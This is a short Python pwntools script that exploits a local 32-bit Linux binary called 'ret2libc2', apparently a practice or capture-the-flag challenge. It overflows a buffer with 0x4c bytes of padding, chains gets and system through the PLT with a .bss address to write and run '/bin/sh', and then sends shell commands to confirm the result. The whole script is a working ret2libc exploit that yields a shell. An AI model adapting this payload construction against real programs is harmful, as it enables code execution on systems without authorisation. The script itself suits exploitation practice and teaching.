from pwn import *
context.update(arch="i386", os="linux", log_level="info")
BIN = "../bin/ret2libc2"
OFFSET = 0x4c
GETS_PLT = 0x08049040
SYSTEM_PLT = 0x08049060
BSS = 0x0804c040
def main():
    p = process(BIN)
    p.recvuntil(b"name:")
    payload = flat(
        b"A" * OFFSET,
        GETS_PLT,
        SYSTEM_PLT,
        BSS,
        BSS,
    )
    log.info("payload = %s", payload.hex())
    p.sendline(payload)
    p.recvuntil(b"done.")
    p.sendline(b"/bin/sh")
    sleep(0.3)
    p.sendline(b"id; echo PWNED_RET2LIBC2; exit")
    print(p.recvall(timeout=3).decode("latin-1"))
if __name__ == "__main__":
    main()
